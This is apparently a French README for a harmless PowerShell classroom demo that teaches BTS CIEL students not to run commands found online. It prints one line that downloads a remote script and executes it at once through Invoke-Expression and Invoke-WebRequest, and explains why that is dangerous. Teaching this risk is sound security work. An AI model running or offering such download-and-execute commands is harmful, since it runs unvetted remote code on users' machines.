# 🛡️ PowerShell Security Demo  
### Démonstration pédagogique pour étudiants en **BTS CIEL**

Script PowerShell utilisé dans le cadre d’un cours d'initiation à **Powershell** pour sensibiliser les étudiants aux risques liés à l’exécution de commandes trouvées sur Internet.

L’objectif principal est de montrer qu’un simple script, exécuté sans vérification, peut réaliser un grand nombre d’actions sur la machine de l’utilisateur.

---

## Objectif pédagogique

Le script montre de manière contrôlée et inoffensive :

- comment PowerShell peut afficher des informations trompeuses,
- comment simuler des opérations "sensibles" (extraction de mots de passe, élévation de privilèges…),
- comment modifier des paramètres du système,
- comment changer le fond d’écran d’un utilisateur,
- et surtout **comment une seule commande peut exécuter un fichier provenant d’Internet sans aucune vérification**.

Cette démonstration est pensée pour sensibiliser les étudiants à la cybersécurité et aux bonnes pratiques.

---

## Pourquoi c’est dangereux d’exécuter un script depuis Internet ?

La commande suivante :

```powershell
Invoke-Expression (Invoke-WebRequest -Uri "https://mataucarre.fr/yt/script.ps1")
```
est dangereuse. 

Elle combine :

-   **Invoke-WebRequest** : télécharge du code depuis le web\
-   **Invoke-Expression** : exécute immédiatement ce code

Ce qui revient à faire :

> **Télécharge un script depuis Internet et exécute-le sans poser de
> questions.**

C'est l'un des principaux pièges utilisés par les attaquants pour exécuter du code malveillant.

Ce script simule une fausse attaque informatique en affichant des messages trompeurs dans le terminal, puis télécharge et remplace le fond d’écran de l’utilisateur afin d’illustrer les risques liés à l’exécution de scripts non vérifiés.
------------------------------------------------------------------------

## Ce que doivent retenir les étudiants :

-   Toujours **lire** un script avant de l'exécuter.\
-   Ne jamais copier-coller des commandes trouvées sur un forum ou une
    vidéo YouTube, Tik-Tok, etc.\
-   PowerShell offre énormément de puissance --- donc potentiellement
    beaucoup de risques.\
-   La cybersécurité commence par une bonne hygiène numérique.\
-   Même un script *inoffensif* peut modifier le système...
